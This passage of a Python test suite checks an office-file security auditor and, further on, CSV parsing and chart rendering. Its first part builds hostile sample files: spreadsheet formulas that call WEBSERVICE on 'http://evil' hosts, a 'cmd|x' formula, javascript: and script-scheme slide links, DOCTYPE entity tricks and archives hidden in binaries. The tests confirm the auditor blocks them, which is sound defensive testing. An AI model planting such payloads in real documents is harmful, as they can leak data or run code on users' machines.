            await _export("m.odt", _odf("text", para, manifest_xml=bad_dt + manifest)) or ""
        ), bad_dt
    in_content = {
        "META-INF/manifest.xml": manifest,
        "content.xml": f"{doctype}<office:document-content {odf_ns}/>",
    }
    assert "DOCTYPE" in (await _export("m.odt", _zip(in_content)) or "")
    in_ooxml = {
        "[Content_Types].xml": content_types,
        "xl/workbook.xml": f'{doctype}<workbook xmlns="{ss_ns}"/>',
    }
    assert "DOCTYPE" in (await _export("m.xlsx", _zip(in_ooxml)) or "")

    class _Dribble(io.BytesIO):
        """Return one byte per read so every declaration straddles reads."""

        def read(self, size: int | None = -1) -> bytes:
            return super().read(1 if size else 0)

    def _drain(raw: str, *, allow: bool) -> None:
        guard = xml_guard._SafeXmlGuardStream(_Dribble(raw.encode()), allow_odf_manifest_doctype=allow)
        while guard.read(65_536):
            pass

    _drain(xml_decl + doctype + manifest, allow=True)
    for raw, allow in ((doctype + manifest, False), (doctype + doctype, True), (doctype[:-1] + " [", True)):
        with pytest.raises(ValueError, match="DOCTYPE"):
            _drain(raw, allow=allow)

    secret = {"k.txt": left + right}
    for comment in (b"c" * 62_000, b"PK\x05\x06" + b"c" * 62_000):
        hidden = b"MZ" + b"x" * 300 + _zip(secret, comment=comment) + b"\x00" * 10_240
        for name, data in (
            ("h.bin", hidden),
            ("h.zip", _zip({"a.bin": hidden})),
            ("h.tar", _tar({"a.bin": hidden})),
            ("h.tar.gz", _tar({"a.bin": hidden}, "w:gz")),
            ("h.gz", gzip.compress(hidden)),
            ("h.xlsx", _zip({"[Content_Types].xml": content_types, "xl/media/i.png": hidden})),
        ):
            assert await _export(name, data) is not None, name
        assert await _snapshot({"./a.bin": hidden}) is not None
        assert await _snapshot({"./a.zip": _zip({"a.bin": hidden})}) is not None
    padded = b"\x7fELF" + b"data" * 40_000 + b"\x00" * 10_240
    assert await _export("plain.bin", padded) is None
    assert await _snapshot({"./plain.bin": padded}) is None

    def _writer(formula: str) -> bytes:
        return _odf("text", f"<text:p><text:expression text:formula={quoteattr(formula)}/></text:p>")

    def _slide_link(href: str) -> bytes:
        attrs = f'presentation:action="show" xlink:href={quoteattr(href)}'
        return _odf("presentation", f"<presentation:event-listener {attrs}/>")

    for formula in ('ooow:"http://acme.com"', 'ooow:"a|b"', 'ooow:"#1 ""x"""'):
        assert await _export("w.odt", _writer(formula)) is None, formula
    for formula in (
        'ooow:WEBSERVICE("http://acme.com")',
        "ooow:http://acme.com",
        "ooow:cmd|x",
        'ooow:"a',
        'ooow:"a"|b',
    ):
        assert await _export("w.odt", _writer(formula)) is not None, formula
    assert await _export("s.odp", _slide_link("#Q1..Q2")) is None
    for href in ("#http://x", "../a", "..", "#a\\b", "#file:x", "#javascript:x", "#vnd.sun.star.script:x"):
        assert await _export("s.odp", _slide_link(href)) is not None, href

    evil_doc = (
        f'<office:document {odf_ns} office:mimetype="application/vnd.oasis.opendocument.spreadsheet"><office:body>'
        "<office:spreadsheet><table:table><table:table-row><table:table-cell "
        'table:formula="of:=WEBSERVICE(&quot;http://evil/&quot;)"/></table:table-row></table:table>'
        "</office:spreadsheet></office:body></office:document>"
    )
    good_doc = evil_doc.replace("WEBSERVICE(&quot;http://evil/&quot;)", "SUM([.A1:.A3])")
    prologs = (
        "<!--" + "x>" * 50_000 + "-->",
        "<?p " + "y" * 20_000 + "?>",
        " \n" * 10_000,
        "<?a?>\n<!--b-->" * 5_000,
    )
    for prolog in prologs:
        for enc in ("utf-8", "utf-16"):
            for doc, blocked in ((evil_doc, True), (good_doc, False)):
                raw_doc = (prolog + doc).encode(enc)
                assert flat_odf.looks_like_flat_odf_bytes(raw_doc)
                assert flat_odf.stream_looks_like_flat_odf(raw_doc[:7], io.BytesIO(raw_doc[7:]))
                for name, data in (
                    ("f.xml", raw_doc),
                    ("f.zip", _zip({"a.xml": raw_doc})),
                    ("f.tar", _tar({"a.xml": raw_doc})),
                    ("f.tar.gz", _tar({"a.xml": raw_doc}, "w:gz")),
                    ("f.xml.gz", gzip.compress(raw_doc)),
                ):
                    assert (await _export(name, data) is not None) is blocked, (prolog[:8], enc, name)
    assert await _export("f.xml", evil_doc.replace("urn:oasis", "urn:oasi&#0115;").encode()) is not None
    entity_ns = evil_doc.replace("urn:oasis:names:tc:open", "&u;").replace("application/vnd.oasis.open", "x")
    assert await _export("f.xml", f'<!DOCTYPE a [<!ENTITY u "urn:oasis:">]>{entity_ns}'.encode()) is not None

    t0 = time.perf_counter()
    for other in (
        b"",
        b"<",
        b"plain text urn:oasis:names:tc:opendocument",
        b"\x89PNG\r\n" + b"\x00" * 9_000_000,
        b"<?xml version='1.0'?><!-- c --><root>" + b"<a/>" * 2_000_000 + b"</root>",
        b"<!DOCTYPE html><html><body>urn:oasis:names:tc:opendocument</body></html>",
        b"<!---->" * 1_000_000,
        b"<!--" + b"x" * 9_000_000,
        b"<document/>",
    ):
        assert not flat_odf.looks_like_flat_odf_bytes(other)
    assert time.perf_counter() - t0 < 2.0
    assert await _export("n.xml.gz", gzip.compress(prologs[0].encode() + b"<root/>")) is None


def test_v13_audit_ods_condition_named_range_deferred() -> None:
    """Opus 5.6 v13 M-1: ODS conditions (`table:content-validation`, `calcext:condition`, `style:map`) referencing
    post-table `<table:named-range>` definitions MUST export cleanly, while undeclared names and unsafe functions
    remain blocked!"""
    import io
    import zipfile

    from sandbox_mcp.office.audit import archives

    def _make_ods(
        *,
        validation_cond: str = "",
        cf_val: str = "",
        map_cond: str = "",
        named_ranges_xml: str = '<table:named-expressions><table:named-range table:name="TaxRate" table:base-cell-address="$Sheet1.$A$1" table:cell-range-address="$Sheet1.$B$1"/></table:named-expressions>',
    ) -> bytes:
        ns = (
            'xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" '
            'xmlns:style="urn:oasis:names:tc:opendocument:xmlns:style:1.0" '
            'xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0"'
        )
        styles_blk = (
            f'<office:automatic-styles><style:style style:name="ce1" style:family="table-cell">'
            f'<style:map style:condition="{map_cond}" style:apply-style-name="Default"/>'
            f"</style:style></office:automatic-styles>"
            if map_cond
            else ""
        )
        val_blk = (
            f'<table:content-validations><table:content-validation table:name="v1" table:condition="{validation_cond}"/></table:content-validations>'
            if validation_cond
            else ""
        )
        cf_blk = (
            f'<calcext:conditional-formats><calcext:conditional-format calcext:target-range-address="Sheet1.A1:A10">'
            f'<calcext:condition calcext:value="{cf_val}" calcext:apply-style-name="Default"/>'
            f"</calcext:conditional-format></calcext:conditional-formats>"
            if cf_val
            else ""
        )
        content = (
            f'<?xml version="1.0" encoding="UTF-8"?>'
            f"<office:document-content {ns}>"
            f"{styles_blk}"
            f"<office:body><office:spreadsheet>"
            f"{val_blk}"
            f'<table:table table:name="Sheet1">'
            f"<table:table-row><table:table-cell/></table:table-row>"
            f"{cf_blk}"
            f"</table:table>"
            f"{named_ranges_xml}"
            f"</office:spreadsheet></office:body></office:document-content>"
        ).encode()
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("mimetype", b"application/vnd.oasis.opendocument.spreadsheet")
            zf.writestr("content.xml", content)
        return buf.getvalue()

    assert (
        archives.audit_ooxml_zip_stream(
            _make_ods(validation_cond="of:is-true-formula([.A1]&gt;TaxRate)"), expect_ooxml=True
        )
        is None
    )
    assert (
        archives.audit_ooxml_zip_stream(_make_ods(cf_val="formula-is([.A1]&gt;TaxRate)"), expect_ooxml=True)
        is None
    )
    assert (
        archives.audit_ooxml_zip_stream(_make_ods(map_cond="formula-is([.A1]&gt;TaxRate)"), expect_ooxml=True)
        is None
    )
    assert (
        archives.audit_ooxml_zip_stream(
            _make_ods(validation_cond="of:is-true-formula([.A1]&gt;NoSuchName)"), expect_ooxml=True
        )
        is not None
    )
    assert (
        archives.audit_ooxml_zip_stream(
            _make_ods(cf_val="formula-is([.A1]&gt;NoSuchName)"), expect_ooxml=True
        )
        is not None
    )
    assert (
        archives.audit_ooxml_zip_stream(
            _make_ods(validation_cond='of:is-true-formula(WEBSERVICE("http://evil.example")&gt;TaxRate)'),
            expect_ooxml=True,
        )
        is not None
    )
    assert (
        archives.audit_ooxml_zip_stream(
            _make_ods(
                validation_cond="of:is-true-formula([.A1]&gt;BadExpr)",
                named_ranges_xml='<table:named-expressions><table:named-expression table:name="BadExpr" table:expression="of:=WEBSERVICE(&quot;http://evil.example&quot;)"/></table:named-expressions>',
            ),
            expect_ooxml=True,
        )
        is not None
    )


def test_load_table_splits_a_csv_saved_with_semicolons_at_its_semicolons(tmp_path, capsys):
    eu = tmp_path / "eu.csv"
    eu.write_bytes(
        b'\xef\xbb\xbfName;Amount;Rate;Units;Due\r\nAcme;1.250,50;4,5;1.250;31.12.2025\r\n"Beta; Co";300;5;2.000;01.02.2026\r\n'
    )
    df = csv_files.load_table(str(eu))
    assert list(df.columns) == ["Name", "Amount", "Rate", "Units", "Due"]
    assert df["Name"].tolist() == ["Acme", "Beta; Co"]
    assert df["Amount"].tolist() == ["1.250,50", "300"]
    assert df["Rate"].tolist() == [4.5, 5.0]
    assert df["Units"].tolist() == ["1.250", "2.000"]
    assert df["Due"].tolist() == ["31.12.2025", "01.02.2026"]
    csv_files.inspect_files(str(eu))
    assert "2x5" in capsys.readouterr().out
    assert csv_files.load_table(str(eu), sep=";", thousands=".", decimal=",")["Amount"].tolist() == [
        1250.5,
        300,
    ]

    dots = tmp_path / "dots.csv"
    dots.write_text("Name;Rate;Amount\nAcme;4.5;1,250\nBeta;5.25;2,000\n", encoding="utf-8")
    df = csv_files.load_table(str(dots))
    assert df["Rate"].tolist() == [4.5, 5.25] and df["Amount"].tolist() == ["1,250", "2,000"]


@pytest.mark.parametrize(
    ("text", "columns", "first"),
    [
        ("Name,Notes\nAcme,senior; secured\nBeta,none\n", ["Name", "Notes"], ["Acme", "senior; secured"]),
        ('Name,"Notes; other"\nAcme,"a; b"\nBeta,"c; d"\n', ["Name", "Notes; other"], ["Acme", "a; b"]),
        ("A;B,Rate\nUS;CA,1.5\n", ["A;B", "Rate"], ["US;CA", 1.5]),
        ("Notes\nsenior; secured\nnone\n", ["Notes"], ["senior; secured"]),
        ("a;b\tc\nd;e\tf\n", ["a;b\tc"], ["d;e\tf"]),
    ],
)
def test_load_table_reads_other_csvs_at_their_commas(tmp_path, text, columns, first):
    path = tmp_path / "plain.csv"
    path.write_text(text, encoding="utf-8")
    df = csv_files.load_table(str(path))
    assert list(df.columns) == columns and df.iloc[0].tolist() == first


def _drawn_bars(monkeypatch: pytest.MonkeyPatch, draw) -> list[tuple[float, float]]:
    """Where each bar that ``draw`` makes starts, and how tall it is."""
    from matplotlib.axes import Axes

    bars: list[tuple[float, float]] = []
    real = Axes.bar

    def spy(self, *args, **kwargs):
        made = real(self, *args, **kwargs)
        bars.extend((round(float(b.get_y()), 6), round(float(b.get_height()), 6)) for b in made)
        return made

    monkeypatch.setattr(Axes, "bar", spy)
    draw()
    return bars


WATERFALLS = [
    (["FY23 EBITDA", "Price", "Volume", "FX"], [100, 12, 5, -8], [(0, 100), (100, 12), (112, 5), (109, 8)]),
    (["Price", "Volume", "Net new debt"], [12, 5, 3], [(0, 12), (12, 5), (17, 3)]),
    (["Price", "Volume", "Mix"], [5, 3, 8], [(0, 5), (5, 3), (8, 8)]),
    (
        ["Opening", "Debt", "Growth", "Closing"],
        [3.5, 0.9, -0.3, 4.1],
        [(0, 3.5), (3.5, 0.9), (4.1, 0.3), (0, 4.1)],
    ),
    (
        ["FY23", "Price", "FX", "FY24"],
        [100.2, 12.3, -3.1, 109.5],
        [(0, 100.2), (100.2, 12.3), (109.4, 3.1), (0, 109.5)],
    ),
    (["Start", "Other", "Total"], [10, 5, 18], [(0, 10), (10, 5), (0, 18)]),
    (
        ["Revenue", "Costs", "Gross profit", "Overheads"],
        [100, -60, 40, -25],
        [(0, 100), (40, 60), (0, 40), (15, 25)],
    ),
]


@pytest.mark.parametrize(("labels", "values", "bars"), WATERFALLS)
def test_waterfalls_draw_only_real_totals_from_zero(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    labels: list[str],
    values: list[float],
    bars: list[tuple[float, float]],
) -> None:
    from sandbox_mcp.pptx_builder.charts import _render_chart_png
    from sandbox_mcp.pptx_builder.theme_choice import resolve_theme

    chart = {"type": "waterfall", "labels": labels, "series": [{"name": "v", "values": values}]}
    theme = resolve_theme("institutional")
    with monkeypatch.context() as m:
        assert (
            _drawn_bars(m, lambda: waterfall.save_waterfall(str(tmp_path / "w.png"), labels, values)) == bars
        )
    with monkeypatch.context() as m:
        assert _drawn_bars(m, lambda: _render_chart_png(chart, 5_000_000, 3_000_000, theme)) == bars


def test_waterfall_totals_that_are_given_are_kept(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from sandbox_mcp.pptx_builder.charts import _render_chart_png
    from sandbox_mcp.pptx_builder.theme_choice import resolve_theme

    labels, values, theme = ["Start", "Step", "Result"], [10, 5, 14], resolve_theme("institutional")
    rows = [{"stage": lbl, "val": v} for lbl, v in zip(labels, values, strict=True)]
    rows[-1]["isTotal"] = True
    for draw in (
        lambda: waterfall.save_waterfall(str(tmp_path / "w.png"), labels, values, totals=[0, -1]),
        lambda: _render_chart_png(
            {"type": "waterfall", "labels": labels, "values": values, "totals": [0, -1]},
            5_000_000,
            3_000_000,
            theme,
        ),
        lambda: _render_chart_png(
            {"type": "waterfall", "xKey": "stage", "data": rows}, 5_000_000, 3_000_000, theme
        ),
    ):
        with monkeypatch.context() as m:
            assert _drawn_bars(m, draw) == [(0, 10), (10, 5), (0, 14)]


def test_a_stacked_deck_chart_keeps_negative_parts_below_zero(monkeypatch: pytest.MonkeyPatch) -> None:
    from sandbox_mcp.pptx_builder.charts import _render_chart_png
    from sandbox_mcp.pptx_builder.theme_choice import resolve_theme

    series = [{"name": n, "values": [v]} for n, v in (("Core", 100), ("NewCo", -30), ("Other", 20))]
    chart = {"type": "stacked_bar", "labels": ["2026"], "series": series}
    bars = _drawn_bars(
        monkeypatch, lambda: _render_chart_png(chart, 5_000_000, 3_000_000, resolve_theme("institutional"))
    )
    assert bars == [(0, 100), (0, -30), (100, 20)]


@pytest.mark.parametrize(
    ("labels", "values", "totals"),
    [
        (["FY23", "Price", "FX", "FY24"], [100, 12, -3, 110], {0, 3}),
        (["FY23 EBITDA", "Price", "Volume", "FX", "FY24 EBITDA"], [100, 12, 5, -8, 110], {0, 4}),
        (["FY23", "Price", "FX", "FY24"], [1000, 120, -30, 1095], {0, 3}),
        (["Start", "Price", "FX", "LTM"], [100, 12, -3, 110], {0, 3}),
        (["2024A", "Price", "FX", "2025E"], [100, 12, -3, 110], {0, 3}),
        (["Q4 23", "Price", "FX", "Q4 24"], [100, 12, -3, 110], {0, 3}),
        (["Dec-23", "Q1", "Q2", "Dec-24"], [100, 12, -3, 110], {0, 3}),
        (["Start", "Price", "FX", "EBIT"], [100, 12, -3, 110], {0, 3}),
        (["Start", "Inflows", "Fees", "NAV"], [100, 12, -3, 110], {0, 3}),
        (["Opening debt", "Drawn", "Repaid", "Debt"], [100, 12, -3, 110], {0, 3}),
        (["期初", "价格", "数量", "期末"], [100, 12, -3.5, 108.5], {0, 3}),
        (["Price", "Volume", "Mix", "FX"], [12, 5, -3, -8], {0}),
        (["Price", "Volume", "Mix"], [5, 3, 8], {0}),
        (["FY23", "Price", "Volume", "FX"], [100, 12, -3, 110], {0}),
        (["Start", "Price", "FX", "EBITDA growth"], [100, 12, -3, 110], {0}),
        (["FY23", "Price", "FX", "FY24"], [100, 12, -3, 130], {0}),
        (["Q1", "Q2", "Q3"], [10, 5, 15], {0}),
        (["2022", "2023", "2024E"], [125, 110, 235], {0}),
    ],
)
def test_a_waterfalls_closing_level_may_be_off_the_sum_by_rounding(
    labels: list[str], values: list[float], totals: set[int]
) -> None:
    assert waterfall.waterfall_totals(labels, values) == totals


def _chart_drawing(draw, monkeypatch: pytest.MonkeyPatch, method: str) -> list[list[float]]:
    """What was given to ``Axes.bar``, ``barh`` or ``plot`` as values, call by call."""
    from matplotlib.axes import Axes

    calls: list[list[float]] = []
    real = getattr(Axes, method)

    def spy(self, at, values, *args, **kwargs):
        calls.append(list(values))
        return real(self, at, values, *args, **kwargs)

    with monkeypatch.context() as m:
        m.setattr(Axes, method, spy)
        assert draw()
    return calls


@pytest.mark.parametrize(
    ("kind", "method"), [("bar", "bar"), ("stacked_bar", "bar"), ("horizontal_bar", "barh")]
)
def test_a_deck_chart_leaves_out_missing_values(
    monkeypatch: pytest.MonkeyPatch, kind: str, method: str
) -> None:
    from sandbox_mcp.pptx_builder.charts import _render_chart_png
    from sandbox_mcp.pptx_builder.theme_choice import resolve_theme

    values = [4, None, 0, "n/a", "(1,200)", float("nan")]
    chart = {"type": kind, "labels": list("abcdef"), "series": [{"name": "v", "values": values}]}
    drawn = _chart_drawing(
        lambda: _render_chart_png(chart, 5_000_000, 3_000_000, resolve_theme("institutional")),
        monkeypatch,
        method,
    )
    assert drawn == [[4, 0, -1200]]


def test_a_deck_line_has_a_gap_and_a_waterfall_no_bar_for_a_missing_value(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from sandbox_mcp.pptx_builder.charts import _render_chart_png
    from sandbox_mcp.pptx_builder.theme_choice import resolve_theme

    theme = resolve_theme("institutional")
    line = {"type": "line", "xKey": "y", "data": [{"y": "a"}, {"y": "b", "v": 2}, {"y": "c", "v": 3}]}
    [[first, *rest]] = _chart_drawing(
        lambda: _render_chart_png(line, 5_000_000, 3_000_000, theme), monkeypatch, "plot"
    )
    assert math.isnan(first) and rest == [2, 3]
    steps = {
        "type": "waterfall",
        "labels": ["Start", "Price", "FX"],
        "series": [{"name": "v", "values": [10, None, -4]}],
    }
    assert _drawn_bars(monkeypatch, lambda: _render_chart_png(steps, 5_000_000, 3_000_000, theme)) == [
        (0, 10),
        (6, 4),
    ]


def test_a_chart_without_any_value_is_not_drawn() -> None:
    from sandbox_mcp.pptx_builder.charts import _render_chart_png
    from sandbox_mcp.pptx_builder.theme_choice import resolve_theme

    chart = {"type": "bar", "labels": ["a", "b"], "series": [{"name": "v", "values": [None, "n/a"]}]}
    assert _render_chart_png(chart, 5_000_000, 3_000_000, resolve_theme("institutional")) is None


@pytest.mark.parametrize(
    ("header", "values", "adds"),
    [
        ("Year", [2024, 2025], False),
        ("Vintage year", [2019, 2021], False),
        ("Rank", [1, 2], False),
        ("Leverage", [4.1, 5.2], False),
        ("EV/EBITDA", [11.0, 9.5], False),
        ("Share price", [102.5, 88.0], False),
        ("Year 1", [100, 120], True),
        ("FY2024", [2010.0, 1990.0], True),
        ("Revenue", [10, 20], True),
        ("Gross margin", [1200.0, 900.0], True),
        ("% of total", [0.4, 0.6], True),
        ("Units", [2000, 1950], True),
        ("Amount due", [2000, 1950], True),
        ("Due", [2027, 2030], False),
        ("BP", [40.0, 60.0], True),
        ("BP plc", [40.0, 60.0], True),
        ("Spread (bp)", [450, 500], False),
        ("Change bps", [25, 50], False),
    ],
)
def test_only_columns_that_add_up_are_totalled(header: str, values: list[float], adds: bool) -> None:
    assert column_meaning.adds_up(header, values) is adds


def test_the_total_row_leaves_out_years_unless_asked(tmp_path: Path) -> None:
    rows = [{"Fund": "A", "Year": 2023, "Commitment": 10.0}, {"Fund": "B", "Year": 2024, "Commitment": 20.0}]
    rep = excel_report.ExcelReport("Funds")
    ws = rep.add_sheet("S")
    hdr, end = rep.add_table(ws, rows, total_row=True)
    assert ws.cell(row=end, column=2).value is None
    assert ws.cell(row=end, column=3).value == f"=SUM(C{hdr + 1}:C{end - 1})"
